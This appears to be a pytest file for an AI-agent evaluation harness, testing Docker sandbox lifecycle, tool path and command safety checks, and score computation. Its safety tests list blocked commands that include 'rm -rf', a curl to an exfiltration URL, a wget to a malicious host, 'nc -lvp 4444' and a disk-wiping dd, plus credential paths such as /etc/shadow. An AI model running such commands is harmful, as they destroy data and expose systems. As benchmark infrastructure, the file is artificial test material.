"""
tests/test_harness.py — Unit tests for sandbox spin-up/teardown, tool safety,
and metrics computation. Uses pytest and mocks Docker calls.
"""

import os
import json
import pytest
from unittest.mock import MagicMock, patch

from harness.sandbox import Sandbox, SandboxError
from harness.tools import _check_command_safety, _check_path_safety, read_file, write_file, run_bash, run_tests
from scoring.metrics import compute_metrics, RunMetrics, _compute_composite_score


# ---------------------------------------------------------------------------
# Sandbox Unit Tests
# ---------------------------------------------------------------------------

@patch("docker.from_env")
def test_sandbox_lifecycle(mock_docker_from_env, tmp_path):
    # Mock Docker Client and Container
    mock_client = MagicMock()
    mock_container = MagicMock()
    mock_container.status = "running"
    mock_docker_from_env.return_value = mock_client
    mock_client.containers.run.return_value = mock_container

    # Create dummy tasks repo structure
    repo_dir = tmp_path / "repo"
    repo_dir.mkdir()
    (repo_dir / "test.py").write_text("print('hello')")

    # Initialize Sandbox
    sb = Sandbox(task_path=str(tmp_path), timeout=60)
    
    # Enter context (spin-up)
    with patch.object(sb, "run_command") as mock_run_cmd:
        mock_run_cmd.return_value = {"exit_code": 0, "stdout": "pip installed"}
        with sb:
            mock_client.containers.run.assert_called_once()
            assert sb.is_running is True
            assert sb.container_id == mock_container.short_id

    # Exit context (teardown)
    mock_container.stop.assert_called_once_with(timeout=5)
    mock_container.remove.assert_called_once_with(force=True)
    assert sb._container is None


@patch("docker.from_env")
def test_sandbox_run_command(mock_docker_from_env, tmp_path):
    mock_client = MagicMock()
    mock_container = MagicMock()
    mock_docker_from_env.return_value = mock_client
    mock_client.containers.run.return_value = mock_container
    mock_container.exec_run.return_value = (0, (b"hello world\n", b""))

    repo_dir = tmp_path / "repo"
    repo_dir.mkdir()

    sb = Sandbox(task_path=str(tmp_path), timeout=60)
    with patch.object(sb, "run_command", wraps=sb.run_command):
        sb.start()
        res = sb.run_command("echo 'hello world'")
        assert res["exit_code"] == 0
        assert "hello world" in res["stdout"]
        sb.teardown()


# ---------------------------------------------------------------------------
# Tool Safety & Functionality Tests
# ---------------------------------------------------------------------------

def test_command_safety_checks():
    # Safe commands
    safe_cmds = [
        "python -m pytest",
        "ls -la",
        "cat calculator.py",
        "python calculator.py 2 3",
    ]
    for cmd in safe_cmds:
        is_safe, reason = _check_command_safety(cmd)
        assert is_safe is True, f"Expected safe: {cmd}. Reason: {reason}"

    # Dangerous commands
    dangerous_cmds = [
        "rm -rf /workspace",
        "rm -r test",
        "curl http://example.com/exfiltrate",
        "wget http://malicious.site",
        "ssh user@host",
        "nc -lvp 4444",
        "chmod 777 script.sh",
        "dd if=/dev/zero of=/dev/sda",
    ]
    for cmd in dangerous_cmds:
        is_safe, reason = _check_command_safety(cmd)
        assert is_safe is False, f"Expected blocked: {cmd}"
        assert len(reason) > 0


def test_path_safety_checks():
    # Safe paths
    safe_paths = [
        "/workspace/calculator.py",
        "/workspace/history.py",
        "/tmp/test_file.txt",
    ]
    for p in safe_paths:
        is_safe, reason = _check_path_safety(p)
        assert is_safe is True, f"Expected safe: {p}. Reason: {reason}"

    # Unsafe paths
    unsafe_paths = [
        "/etc/passwd",
        "/etc/shadow",
        "/root/secret.txt",
        "/proc/1/cmdline",
        "/var/log/syslog",
    ]
    for p in unsafe_paths:
        is_safe, reason = _check_path_safety(p)
        assert is_safe is False, f"Expected blocked: {p}"


@patch("harness.sandbox.Sandbox")
def test_read_file_tool(mock_sandbox):
    mock_sandbox.run_command.return_value = {
        "exit_code": 0,
        "stdout": "def add(a, b): return a + b",
        "stderr": "",
    }
    
    res = read_file("calculator.py", mock_sandbox)
    assert res["success"] is True
    assert "def add" in res["content"]
    assert res["error"] is None

    # Unsafe read path
    res_unsafe = read_file("/etc/passwd", mock_sandbox)
    assert res_unsafe["success"] is False
    assert "not allowed" in res_unsafe["error"] or "outside allowed" in res_unsafe["error"]


@patch("harness.sandbox.Sandbox")
def test_write_file_tool(mock_sandbox):
    mock_sandbox.run_command.return_value = {
        "exit_code": 0,
        "stdout": "",
        "stderr": "",
    }
    
    res = write_file("new_file.py", "print('test')", mock_sandbox)
    assert res["success"] is True
    assert res["bytes_written"] == 13
    assert res["error"] is None

    # Unsafe write path
    res_unsafe = write_file("/etc/shadow", "data", mock_sandbox)
    assert res_unsafe["success"] is False
    assert "not allowed" in res_unsafe["error"] or "outside allowed" in res_unsafe["error"]


# ---------------------------------------------------------------------------
# Metrics Unit Tests
# ---------------------------------------------------------------------------

def test_composite_score_computation():
    # Scenario 1: Total success, high similarity, efficient steps/time
    score_1 = _compute_composite_score(
        success=True,
        diff_score=1.0,
        steps_taken=5,
        max_steps=50,
        wall_clock=10.0,
        timeout=300.0,
    )
    # success: 60, diff: 25, steps: (1 - 5/50)*10 = 9, time: (1 - 10/300)*5 = 4.83
    # total expected roughly: 60 + 25 + 9 + 4.83 = 98.83
    assert score_1 == pytest.approx(98.83, abs=0.1)

    # Scenario 2: Failed run, low similarity, high steps/time
    score_2 = _compute_composite_score(
        success=False,
        diff_score=0.2,
        steps_taken=45,
        max_steps=50,
        wall_clock=280.0,
        timeout=300.0,
    )
    # success: 0, diff: 5, steps: (1 - 45/50)*10 = 1, time: (1 - 280/300)*5 = 0.33
    # total expected roughly: 0 + 5 + 1 + 0.33 = 6.33
    assert score_2 == pytest.approx(6.33, abs=0.1)


def test_compute_metrics():
    # Setup dummy agent trace and verification result
    agent_trace = {
        "total_steps": 10,
        "total_input_tokens": 5000,
        "total_output_tokens": 1000,
        "wall_clock_seconds": 45.5,
        "completion_reason": "done",
        "success_signal": True,
    }
    
    class DummyVerificationResult:
        passed = 5
        failed = 0
        errors = 0
        total_tests = 5
        success = True
        diff_similarity_score = 0.95
        per_file_scores = {"calculator.py": 0.95}

    metrics = compute_metrics(
        task_id="task_001_fix_bug",
        model="gpt-4o",
        provider="openai",
        agent_trace=agent_trace,
        verification_result=DummyVerificationResult(),
    )

    assert metrics.task_id == "task_001_fix_bug"
    assert metrics.success is True
    assert metrics.total_tokens == 6000
    assert metrics.composite_score > 80.0
